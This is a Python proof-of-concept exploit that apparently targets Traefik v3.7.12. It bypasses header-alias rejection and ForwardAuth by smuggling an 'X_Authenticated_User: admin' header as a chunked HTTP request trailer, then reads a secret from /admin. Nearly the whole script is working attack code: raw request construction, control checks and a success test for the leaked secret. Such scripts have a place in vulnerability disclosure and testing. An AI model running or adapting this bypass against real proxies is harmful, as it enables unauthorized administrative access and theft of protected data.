#!/usr/bin/env python3
"""Traefik v3.7.12: aliasHeadersStrategy=reject (and ForwardAuth) do not cover request trailers.
usage: python3 -I proof.py http://127.0.0.1:8080"""
import json, socket, sys
from urllib.parse import urlsplit

u = urlsplit(sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8080')
HOST, PORT = u.hostname, u.port or 80
# The sign-in service has one built-in account; its token is fixed, so no account needs to be created.
AUTH = b'Authorization: Bearer guest-token-0001\r\n'

def send(raw):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.sendall(raw)
    data = b''
    try:
        while True:
            c = s.recv(65536)
            if not c: break
            data += c
    except socket.timeout:
        pass
    s.close()
    head, _, body = data.partition(b'\r\n\r\n')
    status = int(head.split(b' ', 2)[1]) if head.startswith(b'HTTP/') else 0
    return status, body.decode('latin1')

def req(method, extra=b'', body=b''):
    return (method + b' /admin HTTP/1.1\r\nHost: ' + HOST.encode() + b'\r\n' + AUTH + extra +
            b'Connection: close\r\n' + (b'' if body else b'\r\n') + body)

def fail(msg):
    print('FAIL:', msg); sys.exit(1)

# Control 1: guest cannot read /admin.
st, body = send(req(b'GET'))
print('control 1 (guest GET /admin):', st, body.strip())
if st != 403: fail('control 1 expected 403')
# Control 2: the alias header X_Authenticated_User is rejected by aliasHeadersStrategy=reject.
st, body = send(req(b'GET', b'X_Authenticated_User: admin\r\n'))
print('control 2 (alias header X_Authenticated_User: admin):', st, body.strip())
if st != 400: fail('control 2 expected 400 (aliasHeadersStrategy=reject)')

# Gap: the same alias name sent as a chunked request trailer.
for method in (b'GET', b'PUT'):
    raw = req(method, b'Trailer: X_Authenticated_User\r\nTransfer-Encoding: chunked\r\n',
              b'\r\n1\r\na\r\n0\r\nX_Authenticated_User: admin\r\n\r\n')
    st, body = send(raw)
    print('gap (%s, trailer X_Authenticated_User: admin):' % method.decode(), st, body.strip())
    try:
        j = json.loads(body)
    except ValueError:
        continue
    if st == 200 and j.get('area') == 'admin' and j.get('secret'):
        print('SECRET:', j['secret'])
        print('PROOF: OK')
        sys.exit(0)
fail('gap not shown')
